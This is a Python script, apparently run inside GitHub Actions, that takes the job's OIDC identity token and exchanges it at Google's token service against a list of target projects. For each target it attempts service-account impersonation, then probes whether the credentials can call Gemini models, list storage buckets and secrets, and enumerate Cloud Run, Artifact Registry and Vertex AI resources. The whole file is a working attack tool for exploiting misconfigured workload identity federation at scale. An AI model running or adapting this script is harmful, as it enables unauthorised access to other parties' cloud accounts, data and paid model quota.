import json, os, urllib.request, urllib.parse, urllib.error, base64, time, sys

def http(url, data=None, headers=None, timeout=20, method=None):
    req=urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        r=urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try: return e.code, e.read()[:900]
        except Exception: return e.code, b''
    except Exception as e:
        return 0, ('ERR '+str(e)[:120]).encode()

def oidc(aud):
    u=os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']+'&audience='+urllib.parse.quote(aud, safe='')
    req=urllib.request.Request(u, headers={'Authorization':'Bearer '+os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']})
    r=urllib.request.urlopen(req, timeout=20)
    return json.loads(r.read())['value']

def sts(aud, tok):
    data=urllib.parse.urlencode({'audience':aud,'grant_type':'urn:ietf:params:oauth:grant-type:token-exchange',
      'requested_token_type':'urn:ietf:params:oauth:token-type:access_token',
      'scope':'https://www.googleapis.com/auth/cloud-platform',
      'subject_token_type':'urn:ietf:params:oauth:token-type:jwt','subject_token':tok}).encode()
    return http('https://sts.googleapis.com/v1/token', data, {'Content-Type':'application/x-www-form-urlencoded'}, timeout=25)

def imp(sa, fed):
    url='https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken'%urllib.parse.quote(sa)
    body=json.dumps({'scope':['https://www.googleapis.com/auth/cloud-platform'],'lifetime':'1200s'}).encode()
    return http(url, body, {'Content-Type':'application/json','Authorization':'Bearer '+fed}, timeout=25)

def reason(b):
    try:
        e=json.loads(b.decode('utf8','replace')).get('error',{})
        if isinstance(e,dict):
            for d in (e.get('details') or []):
                if isinstance(d,dict) and d.get('reason'): return d['reason']
            return (e.get('message') or '')[:70]
        return str(e)[:70]
    except Exception:
        return b[:70].decode('utf8','replace')

MODELS=['gemini-3-flash-preview','gemini-3.8-flash','gemini-2.5-flash','gemini-3-flash','gemini-3.1-flash-lite']
LOCS=['global','us-central1']

def model_call(tok, proj):
    out=[]
    for loc in LOCS:
        for m in MODELS:
            u='https://aiplatform.googleapis.com/v1/projects/%s/locations/%s/publishers/google/models/%s:generateContent'%(proj,loc,m)
            body=json.dumps({'contents':[{'role':'user','parts':[{'text':'Reply with exactly: OK'}]}],'generationConfig':{'maxOutputTokens':8,'temperature':0}}).encode()
            c,b=http(u, body, {'Content-Type':'application/json','Authorization':'Bearer '+tok}, timeout=25)
            if c==200:
                try:
                    j=json.loads(b); txt=''
                    parts=(j.get('candidates') or [{}])[0].get('content',{}).get('parts') or []
                    if parts: txt=(parts[0].get('text') or '')[:20]
                except Exception: txt=''
                return {'loc':loc,'m':m,'c':200,'txt':txt}, out
            out.append('%s|%s|%d|%s'%(loc,m,c,reason(b)))
    return None, out

def genai_call(tok, proj):
    for m in ['gemini-3.8-flash','gemini-3-flash-preview','gemini-2.5-flash']:
        u='https://generativelanguage.googleapis.com/v1beta/models/%s:generateContent'%m
        body=json.dumps({'contents':[{'parts':[{'text':'Reply with exactly: OK'}]}]}).encode()
        c,b=http(u, body, {'Content-Type':'application/json','Authorization':'Bearer '+tok,'x-goog-user-project':proj}, timeout=25)
        if c==200: return {'m':m,'c':200}
        if c not in (403,429): return {'m':m,'c':c,'e':reason(b)}
    return {'c':403,'e':'all403'}

def probe(tok, proj, tag):
    res={'tag':tag}
    hit, tries = model_call(tok, proj)
    if hit: res['model']=hit
    else: res['model_e']=tries[-2:] if tries else []
    res['genai']=genai_call(tok, proj)
    tests={
      'crm':'https://cloudresourcemanager.googleapis.com/v1/projects/%s'%proj,
      'gcs':'https://storage.googleapis.com/storage/v1/b?project=%s&maxResults=5'%proj,
      'sm':'https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=3'%proj,
      'run':'https://run.googleapis.com/v2/projects/%s/locations/-/services?pageSize=3'%proj,
      'ar':'https://artifactregistry.googleapis.com/v1/projects/%s/locations/-/repositories?pageSize=3'%proj,
      'ai_models':'https://aiplatform.googleapis.com/v1/projects/%s/locations/global/models?pageSize=3'%proj,
      'ai_eps':'https://aiplatform.googleapis.com/v1/projects/%s/locations/global/endpoints?pageSize=3'%proj,
    }
    res['res']={}
    for k,u in tests.items():
        c,b=http(u, headers={'Authorization':'Bearer '+tok}, timeout=20)
        rec={'c':c}
        if c==200:
            try:
                j=json.loads(b)
                if k=='gcs':
                    its=j.get('items') or []; rec['n']=len(its); rec['names']=[x.get('name') for x in its][:5]
                elif k=='crm':
                    rec['pid']=j.get('projectId'); rec['state']=j.get('lifecycleState'); rec['num']=j.get('projectNumber')
                elif k=='sm':
                    rec['n']=len(j.get('secrets') or [])
                elif k=='run':
                    rec['n']=len(j.get('services') or [])
                elif k=='ar':
                    rec['n']=len(j.get('repositories') or [])
                elif k=='ai_models':
                    rec['n']=len(j.get('models') or []); rec['names']=[x.get('name','').split('/')[-1] for x in (j.get('models') or [])][:5]
                elif k=='ai_eps':
                    rec['n']=len(j.get('endpoints') or []); rec['names']=[x.get('name','').split('/')[-1] for x in (j.get('endpoints') or [])][:5]
            except Exception: pass
        elif c and c!=0:
            rec['e']=reason(b)[:60]
        res['res'][k]=rec
    return res

def main():
    targets=json.load(open('targets2.json'))
    print('TOTAL', len(targets), flush=True)
    n_sts=0; n_imp=0; n_model=0; n_res=0
    for i,t in enumerate(targets):
        p=t['p']; rec={'i':i,'p':p,'n_sa':len(t.get('sas') or [])}
        aud='//iam.googleapis.com/'+p
        try: tok=oidc(aud)
        except Exception as e:
            rec['o']='ERR '+str(e)[:90]; print('RESULT '+json.dumps(rec), flush=True); continue
        c,resp=sts(aud,tok)
        rec['sts']=c
        if c!=200:
            rec['e']=reason(resp); print('RESULT '+json.dumps(rec), flush=True); continue
        n_sts+=1
        fed=json.loads(resp)['access_token']; rec['fed']=base64.b64encode(fed.encode()).decode()[:48]
        num=p.split('/')[1]
        rec['direct']=probe(fed,num,'direct')
        if rec['direct'].get('model'): n_model+=1
        if rec['direct'].get('model') or any(v.get('c')==200 for v in rec['direct'].get('res',{}).values()): n_res+=1
        rec['imp']={}
        for sa in (t.get('sas') or [])[:3]:
            ic,ib=imp(sa,fed); rec['imp'][sa]=ic
            if ic==200:
                n_imp+=1
                sat=json.loads(ib)['accessToken']
                proj=sa.split('@')[1].split('.')[0]
                r=probe(sat,proj,'sa'); rec.setdefault('sa_probe',{})[sa]=r
                if r.get('model'): n_model+=1
                if any(v.get('c')==200 for v in r.get('res',{}).values()): n_res+=1
        print('RESULT '+json.dumps(rec), flush=True)
        time.sleep(0.02)
    print('STATS sts=%d imp=%d model=%d res=%d'%(n_sts,n_imp,n_model,n_res), flush=True)
    print('DONE', flush=True)

main()
